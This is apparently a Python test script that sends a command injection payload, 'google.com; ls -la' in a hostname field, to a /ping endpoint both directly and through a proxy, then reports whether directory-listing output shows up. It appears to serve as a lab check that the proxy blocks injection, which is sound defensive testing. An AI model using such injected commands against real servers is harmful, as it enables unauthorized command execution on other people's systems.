#!/usr/bin/env python3
"""
Command Injection Attack Script
This script tests command injection vulnerabilities in the web server
"""

import requests
import time

def test_command_injection(direct_host, direct_port, proxy_host, proxy_port):
    """
    Test command injection vulnerability directly and through proxy
    
    Args:
        direct_host: Hostname for direct connection to web server
        direct_port: Port for direct connection
        proxy_host: Hostname for proxy connection
        proxy_port: Port for proxy connection
    """
    print("\n=== Testing Command Injection Attack ===\n")
    
    # Normal hostname
    normal_hostname = "google.com"
    
    # Command injection payload
    cmd_injection_payload = "google.com; ls -la"
    
    # Test direct connection (should be vulnerable)
    direct_url = f"http://{direct_host}:{direct_port}/ping"
    print(f"Testing direct connection to {direct_url}")
    
    # Test with normal hostname
    print(f"\n[+] Testing with normal hostname: {normal_hostname}")
    try:
        response = requests.post(direct_url, data={"hostname": normal_hostname}, timeout=5)
        print(f"Status code: {response.status_code}")
        if response.status_code == 200:
            print("Response excerpt:")
            print(response.text[:200] + "..." if len(response.text) > 200 else response.text)
        else:
            print(f"Error: {response.text}")
    except requests.exceptions.RequestException as e:
        print(f"Request failed: {e}")
    
    # Test with command injection payload
    print(f"\n[+] Testing with command injection payload: {cmd_injection_payload}")
    try:
        response = requests.post(direct_url, data={"hostname": cmd_injection_payload}, timeout=5)
        print(f"Status code: {response.status_code}")
        if response.status_code == 200:
            print("Response excerpt:")
            print(response.text[:200] + "..." if len(response.text) > 200 else response.text)
            
            # Check if command output is in the response
            if "total" in response.text and "drwx" in response.text:
                print("\n[!] VULNERABLE: Command injection successful on direct connection")
            else:
                print("\n[-] NOT VULNERABLE: Command injection failed on direct connection")
        else:
            print(f"Error: {response.text}")
    except requests.exceptions.RequestException as e:
        print(f"Request failed: {e}")
    
    # Test through proxy (should be protected)
    proxy_url = f"http://{proxy_host}:{proxy_port}/ping"
    print(f"\nTesting through proxy connection to {proxy_url}")
    
    # Test with normal hostname through proxy
    print(f"\n[+] Testing with normal hostname through proxy: {normal_hostname}")
    try:
        response = requests.post(proxy_url, data={"hostname": normal_hostname}, timeout=5)
        print(f"Status code: {response.status_code}")
        if response.status_code == 200:
            print("Response excerpt:")
            print(response.text[:200] + "..." if len(response.text) > 200 else response.text)
        else:
            print(f"Error: {response.text}")
    except requests.exceptions.RequestException as e:
        print(f"Request failed: {e}")
    
    # Test with command injection payload through proxy
    print(f"\n[+] Testing with command injection payload through proxy: {cmd_injection_payload}")
    try:
        response = requests.post(proxy_url, data={"hostname": cmd_injection_payload}, timeout=5)
        print(f"Status code: {response.status_code}")
        if response.status_code == 200:
            print("Response excerpt:")
            print(response.text[:200] + "..." if len(response.text) > 200 else response.text)
            
            # Check if command output is in the response
            if "total" in response.text and "drwx" in response.text:
                print("\n[!] VULNERABLE: Command injection successful through proxy")
            else:
                print("\n[+] PROTECTED: Command injection blocked by proxy")
        else:
            print(f"Error: {response.text}")
            print("\n[+] PROTECTED: Command injection blocked by proxy")
    except requests.exceptions.RequestException as e:
        print(f"Request failed: {e}")
    
    print("\n=== Command Injection Test Completed ===")

if __name__ == "__main__":
    # For testing directly
    test_command_injection("web-server", "5000", "proxy-bridge", "8080")
